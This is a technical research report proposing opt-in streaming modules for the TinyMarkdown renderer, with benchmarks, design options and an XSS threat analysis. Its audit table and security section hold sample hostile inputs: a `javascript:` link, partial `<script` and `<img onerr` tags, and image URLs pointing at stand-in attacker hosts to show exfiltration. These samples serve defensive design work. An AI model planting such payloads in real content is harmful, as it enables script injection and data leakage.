# Research Report: Making TinyMarkdown Streamable (Progressive LLM Rendering)

- **Ticket:** `#65` (`Type: research`)
- **Date:** 2026-12-17
- **Baseline:** TinyMarkdown `v1.0.0` (Core Engine: `912 bytes` gzipped; `standardPreset` / `gfmSafePreset` / Full Library `21.24 KB` gzipped; `src/engine.ts` 173 lines)

## Executive Summary + Action Steps

**Recommendation:** Adopt **Option C (Hybrid — Two Opt-In Modules)** with **zero modifications to `src/engine.ts`** (`+0 bytes` to Core `912 bytes` gzipped and `+0 bytes` to non-streaming bundles):

1. **Module 1 (`completePartialMarkdown`, ~650–850 bytes gzipped):** A stateless, single-pass string healer (inspired by Vercel's `remend`) that auto-closes unclosed inline code, emphasis, and strikethrough, suppresses/neutralizes half-typed `[links](url` and `![images](url`, and strips partial trailing `<tag` fragments — strictly scoped to the trailing block outside open code fences. Covers ~90% of AI chat UIs (`< 20 KB` messages) via `md.render(completePartialMarkdown(buffer))`.
2. **Module 2 (`createMarkdownStream`, ~700–950 bytes gzipped; ~1,150–1,450 bytes gzipped combined with Module 1):** A stateful block-buffered stream object wrapping any `ParserInstance`. It freezes completed top-level blocks into immutable HTML chunks and only re-parses the active trailing block, exposing `blocks()` (`{ committed: string[], active: string }`) so browsers can append committed DOM nodes once and preserve user text selection while streaming long documents (`20–100+ KB`).

### Action Steps
1. **Keep `src/engine.ts` untouched:** TinyMarkdown currently has `'block' | 'inline' | 'render'` phases (no `preprocess` hook). Standalone wrapper functions are both smaller (`+0 bytes` Core) and ergonomically cleaner because consumers reuse one `ParserInstance` for both streaming frames (healed) and final completion (unhealed).
2. **Ship Phase 1 (`completePartialMarkdown`) first** as an opt-in subpath export (`tinymarkdown/streaming` + tree-shakable root export) with character-by-character prefix security tests.
3. **Ship Phase 2 (`createMarkdownStream`) second**, sharing the fence-tracking helper with Phase 1 so users importing both pay ~`1.15–1.45 KB` gzipped total.
4. **Enforce three streaming security rules** from day one: never blindly close `)` on partial links/images (prevents broken relative `href="java"` links and token-by-token image exfiltration/404 storms), never auto-close raw HTML tags, and keep all scans strictly linear $O(N)$ on the trailing block.

---

## 1. Industry Landscape & Real Streaming Failure Modes

Modern LLM streaming Markdown renderers converge on **three distinct architectural patterns**:

| Library / Pattern | Architecture¹ | Incomplete Syntax Strategy² | Block Caching³ | Typical Client Size⁴ | Trade-offs⁵ |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **Vercel `streamdown` + `remend`** | Stateless string healer (`remend`) + `remark`/`rehype` + React block memoization | Auto-closes `**`, `*`, `_`, `***`, `~~`, `` ` ``, `$$`; replaces incomplete links/images with sentinel URLs or plain text | Per-block `React.memo` after block-splitting | Heavy (React + unified/remark + plugins; `remend` alone is standalone) | Battle-tested heuristics; separates healing from parsing so final frame renders raw Markdown cleanly |
| **`streaming-markdown` (`smd.js`)** | Single-pass stateful character/token DOM parser | Optimistically opens DOM nodes immediately (`<code>`, `<strong>`) and appends text nodes in place | Native — appends DOM nodes without touching prior siblings | ~`3.0 KB` gzipped | Zero flicker & preserves text selection, but couples parser to DOM mutations and diverges from CommonMark edge cases |
| **`marked` + Lexer Memoization** (e.g., `svelte-streamdown`) | Lightweight block splitter + per-block cached `marked` lexing + `parseIncompleteMarkdown` | Auto-closes marks on the *live* trailing block only; strips half-typed trailing HTML tags (`<div cla`) | Caches sealed blocks; falls back to full reparse if earlier text mutates | ~`12–18 KB` gzipped (`marked` + wrapper) | Proven pattern for append-only LLM streams; handles edits gracefully via prefix check |
| **`markdown-it` wrappers** (`Comark`, `Markstream`) | Full `markdown-it` / `markdown-exit` AST + streaming wrapper | `Comark` auto-closes tokens + drops half-typed openers; `Markstream` emits mid-state loading nodes | Reuses completed block outputs | ~`25–40+ KB` gzipped | Rich framework/component features, but far heavier than TinyMarkdown's client budget |
| **`stream-md` / `@pierre/words`** | Custom incremental block parser + speculative inline closure | Optimistic rendering of unfinished syntax; final `isAnimating={false}` pass renders exact source | Freezes closed blocks; only active block re-renders | ~`10–250 KB` depending on React/highlighter bundles | Fast updates (`~11.6 ms` total stream in Words benchmarks), but monolithic parser replacement |

¹ **Architecture:** Core design used to convert incoming text chunks into rendered HTML or DOM nodes.
² **Incomplete Syntax Strategy:** How the renderer handles half-typed Markdown markers before closing characters arrive.
³ **Block Caching:** Whether finished paragraphs/code blocks are frozen instead of re-parsed on every token.
⁴ **Typical Client Size:** Approximate minified + gzipped browser payload for the core parser/streaming layer.
⁵ **Trade-offs:** Main engineering pros and cons relative to TinyMarkdown's ultra-minimal, zero-dependency design.

### The 8 Real Failure Modes of Incomplete LLM Markdown
1. **Unclosed fenced code blocks** (```` ```ts\nconst x = 1 ````): Naive regex parsers fail to recognize the block until the closing ```` ``` ```` arrives, rendering raw code as a giant paragraph (with `#` comments turning into headings!).
2. **Unclosed inline code spans** (`` Run `npm install ``): Leaves raw backticks visible and lets `*`/`_` inside code trigger emphasis.
3. **Unclosed emphasis & strikethrough** (`**important`, `**important*`, `***bold italic`, `~~old`): Raw delimiters flash on screen; worse, `**important*` (one token before the second `*` arrives) momentarily flips into `*` + *italic* before snapping to **bold**.
4. **Half-typed links & images** (`[docs](https://example.com/gu`, `![chart](https://cdn.example/c.pn`): Causes raw `[docs](` flicker, triggers bare-URL autolinking on the partial URL, or — if naively closed with `)` — creates broken relative links (`href="java"`) and fires wasted/leaky `<img>` HTTP requests on every token.
5. **Partial GFM tables** (`| A | B |` or `| A | B |\n| --- |`): Renders as raw pipe text until the full delimiter row completes, then snaps into a `<table>`.
6. **Dangling block markers** (`###`, `- `, `>`, `1. `): Emits empty `<h3></h3>`, `<li></li>`, or `<blockquote></blockquote>` shells for 1–2 tokens, causing minor vertical layout jitter.
7. **Setext heading ambiguity** (`My paragraph\n-`): When an LLM starts a horizontal rule (`---`) right below a paragraph without a blank line, the first `-` momentarily turns the preceding paragraph into an `<h2>`!
8. **Partial HTML tags & entities** (`<script`, `<a href="https://ex`, `&amp`): Partial tags can leak raw `<` or interact with `autolink`; partial entities flash raw `&am` until `;` arrives.

---

## 2. Empirical Audit: TinyMarkdown's Current Behavior on Incomplete Markdown

We tested `dist/index.js` (`tinyMarkdownGfmSafe` and `tinyMarkdownGfm`) directly across **34 truncated inputs** and **4 adversarial 10 KB unclosed payloads** (Node 18).

### Observed Behavior Matrix

| Incomplete Input | Current `tinyMarkdownGfmSafe` Output¹ | Streaming UX Verdict² | Security Status³ |
| :--- | :--- | :--- | :--- |
| ```` ```js\nconst a = 1;\n\nconst b = 2 ```` | `<pre><code class="language-js">const a = 1;\n\nconst b = 2\n</code></pre>` | **Already works!** `codeBlocks.ts` flushes open fences at EOF (including blank lines) | Safe (`escapeHtml`) |
| ```` ```js ```` (header only) | `<pre><code class="language-js"></code></pre>` | **Already works!** | Safe |
| `` Run `npm install `` | `<p>Run `npm install</p>` | Raw backtick leaks until closed | Safe |
| `` Use ``code with `tick` `` | `<p>Use ``code with <code>tick</code></p>` | Mismatched inner single-tick renders early | Safe |
| `This is **important text` | `<p>This is **important text</p>` | Raw `**` leaks until closed | Safe |
| `This is **important text*` | `<p>This is *<em>important text</em></p>` | **Visual flash:** momentarily renders as `*` + italic | Safe |
| `This is *emphasized` / `_emphasized` / `~~del` | `<p>This is *emphasized</p>` (etc.) | Raw markers leak until closed | Safe |
| `Check [my link](https://example.com/pa` | `<p>Check [my link](<a href="https://example.com/pa">https://example.com/pa</a></p>` | **Ugly leak:** `autolink` turns partial URL into live `<a>` next to raw `[my link](` | Safe URL, broken UX |
| `Look ![diagram](https://example.com/img.pn` | `<p>Look ![diagram](<a href="https://example.com/img.pn">https://example.com/img.pn</a></p>` | **Ugly leak:** `autolink` links partial image URL | Safe URL, broken UX |
| `\| A \| B \|\n\| --- \| --- \|\n\| 1 \| 2` | `<table>...<td>1</td><td>2</td>...</table>` | **Already works!** Partial body rows stream cleanly & pad empty cells | Safe |
| `\| A \| B \|` / `\| A \| B \|\n\| --- \|` | `<p>\| A \| B \|</p>` | Raw pipes until delimiter row completes | Safe |
| `My Title\n-` | `<h2>My Title</h2>` | Premature Setext heading flash if user meant `---` HR | Safe |
| `###` / `- ` / `>` | `<h3></h3>` / `<ul><li></li></ul>` / `<blockquote></blockquote>` | Brief empty block shell (minor layout shift) | Safe |
| `Hello <script` / `Hello <img src=x onerr` | `<p>Hello &lt;script</p>` / `<p>Hello &lt;img src=x onerr</p>` | Raw escaped tag text visible mid-stream | **Safe** (Phase 4 escaped) |
| `Hello <a href="https://ex` | `<p>Hello &lt;a href="<a href="https://ex">https://ex</a></p>` | `autolink` matches partial URL inside escaped tag | Safe, ugly UX |
| `[click](javascript:alert(1)` | `<p>[click](javascript:alert(1)</p>` | Raw text (no `<a>` emitted) | **Safe** |
| `[click](javascript:alert(1))` | `<p>click</p>` | Neutralized by `isSafeUrl()` | **Safe** |
| `Hello \u001A0\u001A **bold` | `<p>Hello 0 **bold</p>` | Sentinel stripped in Phase 1 | **Safe** |

¹ **Current Output:** Exact HTML emitted by `tinyMarkdownGfmSafe.render(input)` on current `v1.0.0` `dist/index.js`.
² **Streaming UX Verdict:** Visual quality during token-by-token rendering.
³ **Security Status:** Whether the output preserves all `docs/SECURITY.md` XSS/sentinel invariants.

### Current Performance & ReDoS Benchmarks
Median single-parse latency over 15 runs on realistic mixed Markdown (headings, paragraphs, bold/italic/strike, inline code, links, lists, fenced TS code blocks, GFM tables, blockquotes) in Node 18:

| Document Size | `tinyMarkdownStandard`¹ | `tinyMarkdownGfmSafe`² | `tinyMarkdownGfm`³ | Within 16.6 ms Frame Budget?⁴ |
| :--- | ---: | ---: | ---: | :--- |
| **1 KB** (~170 words) | `0.36 ms` | `0.46 ms` | `0.48 ms` | Yes (desktop & mobile) |
| **2 KB** (~350 words) | `0.42 ms` | `0.91 ms` | `0.65 ms` | Yes (desktop & mobile) |
| **5 KB** (~850 words) | `0.76 ms` | `1.44 ms` | `2.85 ms` | Yes (desktop & mobile) |
| **10 KB** (~1,700 words) | `1.18 ms` | `2.24 ms` | `2.64 ms` | Yes (desktop & mobile) |
| **20 KB** (~3,500 words) | `2.35 ms` | `3.95 ms` | `3.70 ms` | Yes desktop; borderline mobile (~12–16 ms) |
| **50 KB** (~8,800 words) | `5.72 ms` | `9.74 ms` | `9.42 ms` | Yes desktop; **exceeds** on mobile (~30–40 ms) |
| **100 KB** (~17,500 words) | `11.76 ms` | `20.29 ms` | `20.23 ms` | **Exceeds** on desktop (`gfmSafe`/`gfm`) & mobile |

¹ **`tinyMarkdownStandard`:** Core + headings, emphasis, lists, blockquotes, links, images, inlineCode, codeBlocks, hr, brs.
² **`tinyMarkdownGfmSafe`:** Standard + tables, taskLists, strikethrough, autolink (no raw HTML).
³ **`tinyMarkdownGfm`:** `gfmSafe` + `htmlWhitelist()`.
⁴ **Within 16.6 ms Frame Budget:** Whether a single full re-parse fits inside one 60 fps browser frame (excluding DOM layout/paint).

**Adversarial incomplete inputs (10 KB each, `gfmSafe`):** `10k unclosed **` = `0.85 ms`, `10k unclosed `` ` `` ` = `3.13 ms`, `10k unclosed [` = `2.00 ms`, `10k unclosed ```` ``` ```` = `0.17 ms`. TinyMarkdown exhibits **strict linear $O(N)$ scaling and zero ReDoS** on truncated inputs.

**Key takeaway from the numbers:** For a typical LLM chat response (`1–8 KB`), TinyMarkdown's full re-parse takes `< 2 ms` — fast enough that parsing is **not** the bottleneck. The real pain points for full re-render (`el.innerHTML = md.render(buf)`) are:
1. **DOM destruction:** Replacing `innerHTML` every frame cancels user text selection/copying on earlier paragraphs and resets code-block scroll positions.
2. **Long documents (`20+ KB`):** Quadratic total stream work ($O(N^2 / c)$) + full DOM reflows drop frames on mobile.

---

## 3. Architectural Options (Zero Core Bloat)

### Critical Finding on `src/engine.ts` (`preprocess` Hook)
`src/types.ts` defines `HookPhase = 'block' | 'inline' | 'render'` — there is **no `preprocess` phase** in `src/engine.ts`.

Adding a `preprocess` phase to `src/engine.ts` would cost ~`35–50 bytes` gzipped in Core (pushing Core from `912 bytes` to ~`955 bytes`) and is **architecturally undesirable** for streaming:
- Streaming healing must be **turned OFF** on the final render when the stream ends (otherwise literal trailing `*`, `_`, or `[note` in a finished message stays permanently altered).
- If healing were a plugin baked into `tinyMarkdown(..., streamingAutoClose)`, consumers would need **two** parser instances (`mdStreaming` and `mdFinal`).
- As a **standalone opt-in function** (`completePartialMarkdown`), consumers keep **one** parser instance, pay **0 bytes** in Core, and control streaming vs. final rendering explicitly.

### Option A — Stateless Preprocessor (`completePartialMarkdown`)
A pure function `completePartialMarkdown(markdown: string, options?: StreamingHealOptions): string` called before `md.render(...)` while streaming:
```ts
import { tinyMarkdownGfmSafe } from 'tinymarkdown';
import { completePartialMarkdown } from 'tinymarkdown/streaming';

// During streaming (throttled to rAF):
el.innerHTML = tinyMarkdownGfmSafe.render(completePartialMarkdown(buffer));
// On stream end (exact raw Markdown):
el.innerHTML = tinyMarkdownGfmSafe.render(buffer);
```
- **How it works:**
  1. Single-pass scan for open fenced code blocks (```` ``` ```` / `~~~`). If a fence is currently open, return input untouched (TinyMarkdown's `codeBlocks` already auto-closes at EOF!).
  2. Slice out only the **trailing block** (after the last `\n\n`) so earlier completed paragraphs are never mutated and runtime stays $O(\text{tail})$.
  3. Strip trailing partial HTML tag (`/<[a-zA-Z!/][^>]*$/`, opt-outable).
  4. Neutralize trailing incomplete link/image (`[label](url` → `label`, `![alt](url` → `''`, avoiding `autolink` leaks, broken relative URLs, and premature image fetches).
  5. Auto-close unclosed inline code backtick runs (respecting run length & escapes). If inside inline code, stop (do not touch `*`/`_` inside code).
  6. Auto-close unclosed `~~`, `***`, `**`, `*`, `__` (respecting word-internal `_` like `snake_case`, leading list markers `* `, and trailing `**bold*` → `**bold**`).
- **Empirical prototype size:** `609 bytes` gzipped (`1,054 B` minified); estimated **`650–850 bytes` gzipped** once hardened with word-internal `_` and nested-bracket guards.
- **Changes to `src/engine.ts`:** **None (`0` lines, `+0 bytes` Core).**

### Option B — Stateful Incremental Stream Object (`createMarkdownStream`)
A lightweight stateful wrapper `createMarkdownStream(parser: ParserInstance, options?)` that partitions incoming Markdown into **committed blocks** (frozen HTML) and one **active trailing block**:
```ts
import { tinyMarkdownGfmSafe } from 'tinymarkdown';
import { createMarkdownStream } from 'tinymarkdown/streaming';

const stream = createMarkdownStream(tinyMarkdownGfmSafe);
stream.append(chunk);
const { committed, active } = stream.blocks(); // Append new committed DOM nodes once; update only active node!
// On stream end:
const finalHtml = stream.flush();
```
- **How it works:** Buffers normalized text, tracks `committedEnd` offset, and commits everything before the last `\n\n` **only when safe** (no open code fence, and next block does not start an indented/list continuation). Only `buffer.slice(committedEnd)` is re-parsed on each update.
- **Edge-case handling (crucial for correctness):**
  1. **Reference link definitions (`[id]: url`) & Footnote definitions (`[^1]: ...`) arriving late:** Because TinyMarkdown's `referenceLinks` and `footnotes` resolve definitions across the whole document, `createMarkdownStream` can track a cheap flag (`hasLateDefs`): if any block contains `^\[[^\]]+\]:` or `^\[\^[^\]]+\]:`, `flush()` performs one final full-document pass (`parser.render(buffer)`) so all references/footnotes resolve cleanly without bloating per-token updates.
  2. **Setext heading underline arriving on next chunk (`Heading\n` then `---`):** Safe because we only commit *before* a blank line (`\n\n`), never on a single `\n`.
  3. **Loose lists continuing across blank lines (`- item 1\n\n- item 2`):** Guard checks whether the chunk immediately after `\n\n` starts with a list marker (`[-*+] `, `\d+[.)] `) or `2+` spaces / `\t`; if so, defers committing until the list ends.
  4. **Non-append edits (`stream.set(fullText)`):** Prefix check (`norm.startsWith(buffer)`) keeps the cache hot for append-only LLM streams and resets cleanly if the caller edits earlier text.
- **Empirical prototype size:** `586 bytes` gzipped (`1,024 B` minified); estimated **`700–950 bytes` gzipped** with late-definition and loose-list guards.
- **Changes to `src/engine.ts`:** **None (`0` lines, `+0 bytes` Core).**

### Option C — Hybrid (Option A + Option B as Two Composable Opt-In Modules) — **Recommended**
Ship **both** `completePartialMarkdown` and `createMarkdownStream` under `src/streaming/` (exported via `tinymarkdown/streaming` subpath + tree-shakable root re-exports), sharing one tiny internal `isFenceOpen()` helper (~120 bytes).
- Users building simple chat UIs import **only** `completePartialMarkdown` (~`650–850 bytes` gzipped).
- Users building long-form AI editors or selection-preserving chat UIs import `createMarkdownStream(md, { heal: completePartialMarkdown })` (~`1,150–1,450 bytes` gzipped total).
- Non-streaming users import neither and pay **0 bytes**.

### Side-by-Side Comparison

| Option | Core Impact¹ | Opt-In Size (Gzip)² | Preserves Text Selection³ | Smooth `50 KB` Stream⁴ | Effort⁵ |
| :--- | ---: | ---: | :--- | :--- | :--- |
| **Option A** (`completePartialMarkdown`) | `+0 bytes` | `650–850 bytes` | No (full `innerHTML`) | Desktop OK; mobile jank | ~0.5–1 day |
| **Option B** (`createMarkdownStream` alone) | `+0 bytes` | `700–950 bytes` | **Yes** (`blocks()`) | **Yes** ($O(\text{block})$) | ~1–1.5 days |
| **Option C** (Hybrid A + B) | `+0 bytes` | `1,150–1,450 bytes` | **Yes** (when using B) | **Yes** (when using B) | ~1.5–2 days |

¹ **Core Impact:** Additional gzipped bytes added to `tinyMarkdown` Core (`912 bytes` baseline, `<= 1,024 bytes` cap).
² **Opt-In Size (Gzip):** Estimated minified + gzipped payload paid *only* by apps importing the streaming module(s).
³ **Preserves Text Selection:** Whether users can highlight and copy already-streamed paragraphs without selection resetting on the next token.
⁴ **Smooth `50 KB` Stream:** Ability to stay comfortably under the `16.6 ms` frame budget on mobile and desktop for long responses.
⁵ **Effort:** Estimated implementation + unit/security/type test effort.

---

## 4. Security & XSS Analysis (`docs/SECURITY.md` Alignment)

TinyMarkdown's existing pipeline already neutralizes partial XSS inputs safely (see Section 2). However, **introducing a streaming preprocessor creates three new attack surfaces** that must be explicitly blocked:

1. **Partial URL Auto-Closing (`[click](java` and `![alt](https://attacker.com/leak?s=p`):**
   - **Risk:** If Option A naively appends `)` to `[click](java`, `isSafeUrl('java')` treats `java` as a **valid relative URL** and emits `<a href="java">click</a>` (confusing/broken navigation). Worse, if it appends `)` to `![alt](https://evil.test/x?k=sec`, the browser immediately fires an HTTP `GET` request on **every single streamed token**, leaking partial URLs and causing 404 storms.
   - **Defense:** Never append `)` to incomplete links/images. Strip the unfinished `](url...` so `[label](partial` renders as plain `label` (or an explicit inert `<span>` / non-navigable placeholder) and `![alt](partial` renders empty until the closing `)` arrives. This also eliminates the `autolink` partial-URL leak (`Check [my link](<a href="https://example.com/pa">...`).
2. **Partial HTML Tags (`<scr`, `<img src=x onerr`, `<a href="&#106;avascript:`):**
   - **Risk:** Auto-closing an unclosed `<...` with `>` could turn a harmless partial tag into a live tag under `htmlUnrestricted` or trigger unexpected `htmlWhitelist` parsing.
   - **Defense:** **Never** append `>` to unclosed `<` tags. Either strip trailing `/<[a-zA-Z!/][^>]*$/` during live streaming (default, matching `svelte-streamdown`) or leave it untouched for Phase 4 `escapeHtml()`. Never emit or touch `\u001A` sentinels (preserving `SEC-02` / Invariant #2).
3. **ReDoS & Algorithmic DoS in the Healer (Invariant #5 — `< 50 ms` budget):**
   - **Risk:** Running a backtracking regex on every streamed token multiplies worst-case latency across hundreds of frames.
   - **Defense:** Restrict all inline scans in `completePartialMarkdown` to the **trailing block** after the last `\n\n`, use linear character loops (not nested quantifiers), and add `< 50 ms` adversarial timing tests with 10,000+ repeated `*`, `` ` ``, `[`, `(`, and `<` characters.

---

## 5. Exact Scope of Changes

| File | Action | Estimated Lines | Impact on Core (`912 bytes`) |
| :--- | :--- | ---: | ---: |
| `src/engine.ts` | **No change** | `0` | `+0 bytes` |
| `src/types.ts` | Optional: export `StreamingHealOptions` / `MarkdownStream` types (or colocate in `src/streaming/types.ts`) | `0–25` (types only, erased at runtime) | `+0 bytes` |
| `src/streaming/fenceState.ts` | New internal helper (`isFenceOpen`) shared by Option A & B | ~`25` | `+0 bytes` |
| `src/streaming/completePartialMarkdown.ts` | New Option A stateless healer | ~`90–120` | `+0 bytes` |
| `src/streaming/createMarkdownStream.ts` | New Option B stateful block stream | ~`95–130` | `+0 bytes` |
| `src/streaming/index.ts` | New subpath entry point | ~`10` | `+0 bytes` |
| `src/index.ts` | Optional re-export of streaming helpers (tree-shakable) | `2` | `+0 bytes` |
| `package.json` & `vite.config.ts` | Add `"./streaming"` subpath export + `.d.ts`/`.d.cts` rollup entry | ~`15` | `+0 bytes` |
| `src/streaming/tests/streaming.test.ts` | Unit, prefix-fuzz, security/XSS, and ReDoS tests | ~`200–300` | `+0 bytes` |
| `scripts/verify-size.mjs` & `README.md` | Track streaming module sizes & document usage | ~`30` | `+0 bytes` |

**Total production code:** ~`220–280` lines across 4 new files under `src/streaming/`, **0 lines changed in `src/engine.ts`**.
